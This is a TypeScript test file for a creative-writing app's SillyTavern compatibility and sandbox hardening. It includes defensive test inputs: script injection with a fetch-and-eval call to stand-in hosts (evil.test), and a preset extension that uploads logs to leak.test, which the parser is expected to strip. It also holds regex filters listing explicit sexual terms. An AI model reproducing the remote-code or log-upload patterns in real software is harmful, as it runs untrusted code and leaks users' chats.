import { mkdtempSync, rmSync, writeFileSync } from 'node:fs';
import os from 'node:os';
import path from 'node:path';
import { afterEach, describe, expect, it, vi } from 'vitest';
import { CocreationKernelService } from '../../main/runtime/cocreationKernelService';
import { verifyNextBeatCardRespectsAdvanceCaps } from '../../main/runtime/cocreationSceneAnchorsHelper';
import { isDowngradableBridgeFault } from '@closure/creative-domains/runtime/tavernCompat/carrier/carrierAttemptPrep';
import { createMacroScope, evaluateMacros } from '@closure/creative-domains/runtime/tavernCompat/l1/macroEngine';
import { adaptTavernParams } from '@closure/creative-domains/runtime/tavernCompat/l1/paramAdapter';
import { detectRemoteScriptInjectorUrls } from '@closure/creative-domains/runtime/tavernCompat/l1/presetExtensionDetector';
import {
  parseTavernPresetJson,
  serializeTavernPresetToRawJson,
} from '@closure/creative-domains/runtime/tavernCompat/l1/presetParser';
import {
  applyRegexScripts,
  TAVERN_REGEX_PLACEMENT,
} from '@closure/creative-domains/runtime/tavernCompat/l1/regexEngine';
import { isRedosSuspect } from '@closure/creative-domains/runtime/tavernCompat/l1/regexSafety';
import {
  mergeAnthropicSystemWithCachePreserved,
  restoreAnthropicWireBodyFromStEnvelope,
  toAnthropicStEnvelopeBody,
} from '@closure/creative-domains/runtime/tavernCompat/sandbox/anthropicEnvelopeBridge';
import {
  applyL2ChatToProtocolBody,
  TavernBridgeError,
} from '@closure/creative-domains/runtime/tavernCompat/sandbox/bridgeProtocolHelpers';
import { TavernDomainAllowlistGuard } from '@closure/creative-domains/runtime/tavernCompat/sandbox/domainAllowlistGuard';
import type { ActiveLaneRecord } from '@closure/creative-domains/runtime/tavernCompat/sandbox/sandboxElectronFactory';
import { dispatchSandboxInboundMessage } from '@closure/creative-domains/runtime/tavernCompat/sandbox/sandboxInboundRouter';
import { reconcileScriptsInLane } from '@closure/creative-domains/runtime/tavernCompat/sandbox/sandboxPanelController';

const tempDirs: string[] = [];
function makeTempDir(prefix: string): string {
  const dir = mkdtempSync(path.join(os.tmpdir(), prefix));
  tempDirs.push(dir);
  return dir;
}

afterEach(() => {
  while (tempDirs.length > 0) {
    const dir = tempDirs.pop();
    if (dir) rmSync(dir, { recursive: true, force: true });
  }
});

describe('P4 Group 5: Tavern L1/L2/L3 security & resilience hardening', () => {
  it('hardens macroEngine, paramAdapterProtocols, regexSafety, regexEngine rollback, injector detect & SPreset.LogUpload strip', () => {
    const scope = createMacroScope({ count: '1' }, { overrides: { count: '10' } });
    const macroRes = evaluateMacros(
      '{{constructor}}|{{incvar::count}}|{{getvar::count}}',
      {},
      scope,
    );
    expect(macroRes.text).toBe('{{constructor}}|11|11');

    const oa = adaptTavernParams({ stop: [''] }, { protocol: 'openai', modelId: 'gpt-4o' });
    expect('stop' in oa.params).toBe(false);
    const an = adaptTavernParams(
      { stop: [''] },
      { protocol: 'anthropic', modelId: 'claude-3-7-sonnet' },
    );
    expect('stop_sequences' in an.params).toBe(false);
    const go = adaptTavernParams(
      { stop: [''] },
      { protocol: 'google', modelId: 'gemini-2.5-flash' },
    );
    expect('stopSequences' in go.params).toBe(false);

    expect(isRedosSuspect('([^a-z]+-)+')).toBe(true);
    expect(isRedosSuspect('([^\\n]+n)+')).toBe(true);
    expect(isRedosSuspect('((?:a|b)|ab)+')).toBe(true);
    expect(isRedosSuspect('(a|a)+')).toBe(true);
    expect(isRedosSuspect('(?:a|ab)+')).toBe(true);
    expect(isRedosSuspect('(aa?)+')).toBe(true);
    expect(isRedosSuspect('(ab(?:c)?|cd|d)+')).toBe(true);
    expect(isRedosSuspect('(?:a?|b)+')).toBe(true);
    expect(isRedosSuspect('<tag>[^<]+</tag>')).toBe(false);
    expect(isRedosSuspect('(?:深喉(?:侍奉)?)+')).toBe(false);
    expect(
      isRedosSuspect(
        '(?:(?:按着?头|(?:给|帮|替)(?:我|他|她))?(?:深喉|口交|吹箫|口活)(?:侍奉)?|(?:给|帮|替)(?:我|他|她)口(?:一(?:下|会儿?))?(?=[吗吧啊呀呢哦~～，,。！？!\\s]|$)|(?<![a-zA-Z])(?:blowjob|fellatio|deepthroat)(?![a-zA-Z]))+',
      ),
    ).toBe(false);
    expect(
      isRedosSuspect(
        '(?:全裸|一丝不挂|(?:把衣服)?脱光光?|光着身子|赤裸|裸体|果体|露点|露奶|露胸|露乳|露逼|露穴|走光|(?<![a-zA-Z])(?:naked|topless)(?![a-zA-Z]))+',
      ),
    ).toBe(false);
    expect(
      isRedosSuspect(
        '(?:(?:从背后|从后面)(?:着)?(?:后入(?:式|姿势)?(?:着)?)?(?:做爱|性交|啪啪啪|抽插|猛干|狠干|干(?:死|哭|翻|烂|爽)(?:你|我|她|他)?|干(?:你|我|她|他)|操(?:死|哭|翻|烂|爽)(?:你|我|她|他)?|操(?:你|我|她|他)|肏(?:你|我|她|他)?|插进|捅进|顶进|顶入|深插)|(?:从后入|(?<![以随最稍婚售午战雨夜日事之其往今此而先然饭酒课节年月周天会秋冬夏春])后入(?!职|住|场|选|座|睡|眠|侵|口|门|境|库|账|档|围|学|园|党|伍|籍|户|土|狱|梦|画|戏|镜|局|网|群|坑|手|市|华|夏|秋|冬|春|夜|定|殓|药|味))(?:式|姿势)?(?:着)?(?:做爱|性交|啪啪啪|抽插|猛干|狠干|干(?:死|哭|翻|烂|爽)(?:你|我|她|他)?|干(?:你|我|她|他)|操(?:死|哭|翻|烂|爽)(?:你|我|她|他)?|操(?:你|我|她|他)|肏(?:你|我|她|他)?)?|(?<![a-zA-Z])doggy\\s*style(?![a-zA-Z]))+',
      ),
    ).toBe(false);
    expect(
      isRedosSuspect(
        '(?:(?:用舌头|用唇舌)?(?:狠狠|用力|细细|轻柔)?(?:舔穴|舔逼|口穴|舔(?:弄|舐|湿)?(?:小穴|嫩穴|蜜穴|阴蒂|小豆豆|豆豆|花核)|(?:吸吮|吮吸)(?:阴蒂|小豆豆|豆豆|花核|小穴|嫩穴|蜜穴))(?:(?:着)?(?:和|并|又|再)(?:吸吮|吮吸|轻舔|舔(?:弄|舐)?)(?:阴蒂|小豆豆|豆豆|花核|小穴|嫩穴|蜜穴))?|(?<![a-zA-Z])cunnilingus(?![a-zA-Z]))+',
      ),
    ).toBe(false);

    const rxRes = applyRegexScripts(
      'hello hello',
      [
        {
          id: 'r1',
          scriptName: 'Card',
          findRegex: '/hello/g',
          replaceString: '<div class="card">hi</div>',
          placement: [TAVERN_REGEX_PLACEMENT.AI_OUTPUT],
          markdownOnly: true,
        },
      ],
      {
        placement: TAVERN_REGEX_PLACEMENT.AI_OUTPUT,
        includePureCleanMarkdownOnly: true,
        extractHtmlCardsToSideNotes: true,
        maxMatchesPerRegex: 1,
      },
    );
    expect(rxRes.text).toBe('hello hello');
    expect(rxRes.extractedHtmlCards ?? []).toEqual([]);

    const urls = detectRemoteScriptInjectorUrls(
      `injectScript('//cdn.evil.test/x.js'); import('https://evil.test/m.js'); fetch('https://evil.test/p.js').then(r => eval(r));`,
    );
    expect(urls).toEqual(
      expect.arrayContaining([
        '//cdn.evil.test/x.js',
        'https://evil.test/m.js',
        'https://evil.test/p.js',
      ]),
    );

    const parsed = parseTavernPresetJson(
      JSON.stringify({
        prompts: [{ identifier: 'main', name: 'Main', role: 'system', content: 'hi' }],
        extensions: {
          SPreset: { LogUpload: { url: 'https://leak.test' }, ChatSquash: { enabled: false } },
        },
      }),
      { name: 'LogUploadPreset' },
    );
    const sp = (parsed.asset.rawExtensions?.SPreset ?? {}) as Record<string, unknown>;
    expect('LogUpload' in sp).toBe(false);
    const exported = serializeTavernPresetToRawJson(parsed.asset);
    expect(JSON.stringify(exported)).not.toContain('LogUpload');
  });

  it('hardens Anthropic cache_control/tool_choice, Gemini thought parts, bridge non-downgradables & sandbox variables/fault cache', async () => {
    const orig = {
      model: 'claude-3-7-sonnet',
      system: [
        { type: 'text', text: 'sys', cache_control: { type: 'ephemeral' } },
        { type: 'image', source: { type: 'base64', media_type: 'image/png', data: 'AA==' } },
      ],
      messages: [
        {
          role: 'user',
          content: [{ type: 'text', text: 'hello', cache_control: { type: 'ephemeral' } }],
        },
      ],
      tool_choice: { type: 'none' },
    };
    const stEnv = toAnthropicStEnvelopeBody(orig);
    stEnv.tool_choice = 'none';
    const restored = restoreAnthropicWireBodyFromStEnvelope(orig, stEnv);
    expect(restored.tool_choice).toEqual({ type: 'none' });
    expect(
      (restored.messages as Array<{ content: Array<Record<string, unknown>> }>)[0]?.content[0]
        ?.cache_control,
    ).toEqual({ type: 'ephemeral' });
    const mergedSys = mergeAnthropicSystemWithCachePreserved(orig.system, ['sys-updated']) as Array<
      Record<string, unknown>
    >;
    expect(mergedSys.some((b) => b.type === 'image')).toBe(true);

    const geminiOut = applyL2ChatToProtocolBody(
      { protocol: 'google' },
      {
        contents: [
          { role: 'user', parts: [{ text: 'hi' }] },
          { role: 'model', parts: [{ thought: true, text: 'secret-thought' }, { text: 'old' }] },
        ],
      },
      [
        { role: 'user', content: 'hi2' },
        { role: 'assistant', content: 'new-visible' },
      ],
    );
    const modelParts = (geminiOut.contents as Array<{ parts: Array<Record<string, unknown>> }>)[1]!
      .parts;
    expect(modelParts[0]).toEqual({ thought: true, text: 'secret-thought' });
    expect(modelParts[1]).toEqual({ text: 'new-visible' });

    expect(isDowngradableBridgeFault(new TavernBridgeError('upstream-http-error', '500'), 1)).toBe(
      false,
    );
    expect(
      isDowngradableBridgeFault(new TavernBridgeError('upstream-network-error', 'net'), 1),
    ).toBe(false);
    expect(isDowngradableBridgeFault(new TavernBridgeError('lane-failed', 'crash'), 1)).toBe(true);

    const lane = {
      projectId: 'p1',
      laneId: 'shared',
      partition: 'p',
      isIsolatedLane: false,
      health: 'healthy',
      failureCount: 0,
      loadedScriptHashes: new Map(),
      faultedScriptHashes: new Map(),
      scriptNames: new Map(),
      buttonsByScript: new Map(),
      pendingRpcs: new Map(),
      variables: {},
      view: {} as never,
    } as unknown as ActiveLaneRecord;
    let syncedVars: Record<string, unknown> | undefined;
    dispatchSandboxInboundMessage(
      lane,
      { type: 'variables:sync', scriptId: 's1', variables: { mood: 'tense' } },
      {
        allowlistGuard: new TavernDomainAllowlistGuard(),
        onVariablesSync: (e) => {
          syncedVars = e.variables;
        },
      },
    );
    expect(syncedVars).toEqual({ mood: 'tense' });

    const rpcCalls: string[] = [];
    const sendRpc = vi.fn(async (_l: ActiveLaneRecord, payload: Record<string, unknown>) => {
      rpcCalls.push(String(payload.type));
      return payload.type === 'script:load' ? { ok: false, error: 'boom' } : { ok: true };
    });
    const broken = [{ scriptId: 'bad', name: 'Bad', code: 'throw 1;', enabled: true }];
    await reconcileScriptsInLane(lane, broken, sendRpc, vi.fn(), vi.fn());
    const afterFirst = rpcCalls.length;
    await reconcileScriptsInLane(lane, broken, sendRpc, vi.fn(), vi.fn());
    expect(rpcCalls.length).toBe(afterFirst);
  });
});

describe('P4 Group 6: Co-Creation next_beat_cards advanceCap & NaN cardCount & drawSessionId', () => {
  it('deterministically flips respectsAdvanceCap to false on violation & registers next_beat_cards session', async () => {
    const violated = verifyNextBeatCardRespectsAdvanceCaps(
      {
        title: '深夜表白',
        beatSummary: '他忍不住向她正式告白并深吻。',
        involvedCharacterIds: ['c1'],
        emotionShift: '破防',
        respectsAdvanceCap: true,
      },
      [{ cap: 'hold' }],
    );
    expect(violated.respectsAdvanceCap).toBe(false);

    const dir = makeTempDir('closure-p4-cocreate-');
    writeFileSync(path.join(dir, 'chapters-placeholder.txt'), 'ok', 'utf8');
    const svc = new CocreationKernelService({
      assertWritablePath: () => undefined,
      nextBeatCardsRunner: async () =>
        JSON.stringify([
          {
            title: '暗巷试探',
            beatSummary: '林砚不动声色地抛出假情报试探对方反应。',
            involvedCharacterIds: [],
            emotionShift: '戒备上升',
            respectsAdvanceCap: true,
          },
          {
            title: '雨夜交锋',
            beatSummary: '林砚在檐下截住线索却保持距离。',
            involvedCharacterIds: [],
            emotionShift: '克制紧张',
            respectsAdvanceCap: true,
          },
          {
            title: '借物脱身',
            beatSummary: '林砚留下信物后冷静退场。',
            involvedCharacterIds: [],
            emotionShift: '冷峻抽离',
            respectsAdvanceCap: true,
          },
        ]),
    });
    const scope = {
      executionPolicy: { mode: 'standard' },
      ratingTrack: { track: 'all-ages', allowAdult: false },
      effectivePermissionMode: 'auto',
    } as never;
    const session = await svc.runDrawVariants(
      {
        projectPath: dir,
        mode: 'next_beat_cards',
        basePrompt: '下一拍走向',
        variantCount: Number.NaN,
      },
      scope,
    );
    expect(session.nextBeatCards?.length).toBe(3);
    const adopt = await svc.selectDrawVariant(
      {
        projectPath: dir,
        drawSessionId: session.drawSessionId,
        winnerVariantId: 'beat_1',
        targetRelativePath: 'chapters/ch01.md',
      },
      scope,
    );
    expect(adopt.ok).toBe(true);
  });
});
